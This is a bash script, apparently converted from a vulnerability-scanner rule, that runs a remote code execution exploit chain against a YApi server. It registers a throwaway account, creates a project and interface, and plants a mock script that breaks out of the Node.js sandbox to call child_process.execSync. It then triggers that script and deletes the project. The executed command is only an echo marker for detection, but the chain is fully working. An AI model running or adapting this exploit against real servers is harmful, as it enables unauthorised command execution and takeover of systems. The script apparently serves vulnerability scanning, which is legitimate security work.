#!/bin/bash
# Converted from pocs\yapi-rce.yml

redemail="randomLowercase(15)"
redpassword="randomLowercase(15)"
redproject="randomLowercase(8)"
redinterface="randomLowercase(10)"
r1="randomLowercase(10)"
r2="randomLowercase(10)"
r3="randomLowercase(10)"
r4="randomLowercase(10)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/api/user/reg" "Content-Type:application/json;charset=UTF-8" "{\"email\":\"$redemail@qq.com\",\"password\":\"$redpassword\",\"username\":\"$redemail\"}
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/api/group/list"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe POST "$1/api/project/add" "Content-Type:application/json;charset=UTF-8" "{\"name\":\"$redproject\",\"basepath\":\"\",\"group_id\":\"{{group_id}}\",\"icon\":\"code-o\",\"color\":\"cyan\",\"project_type\":\"private\"}
"

echo "Using ./bin/httpie.exe to run rule r3..."
./bin/httpie.exe GET "$1/api/project/get?id={{project_id}}"

echo "Using ./bin/httpie.exe to run rule r4..."
./bin/httpie.exe POST "$1/api/interface/add" "Content-Type:application/json;charset=UTF-8" "{\"method\":\"GET\",\"catid\":\"{{catid}}\",\"title\":\"$redinterface\",\"path\":\"/$redinterface\",\"project_id\":{{project_id}}}
"

echo "Using ./bin/httpie.exe to run rule r5..."
./bin/httpie.exe POST "$1/api/plugin/advmock/save" "Content-Type:application/json;charset=UTF-8" "{\"project_id\":\"{{project_id}}\",\"interface_id\":\"{{interface_id}}\",\"mock_script\":\"const sandbox = this\r\nconst ObjectConstructor = this.constructor\r\nconst FunctionConstructor = ObjectConstructor.constructor\r\nconst myfun = FunctionConstructor('return process')\r\nconst process = myfun()\r\nmockJson = process.mainModule.require(\\"child_process\\").execSync(\\"echo $r1${$r2}$r3^$r4\\").toString()\",\"enable\":true}
"

echo "Using ./bin/httpie.exe to run rule r6..."
./bin/httpie.exe GET "$1/mock/{{project_id}}/$redinterface"

echo "Using ./bin/httpie.exe to run rule r7..."
./bin/httpie.exe POST "$1/api/project/del" "Content-Type:application/json;charset=UTF-8" "{\"id\":{{project_id}}}
"
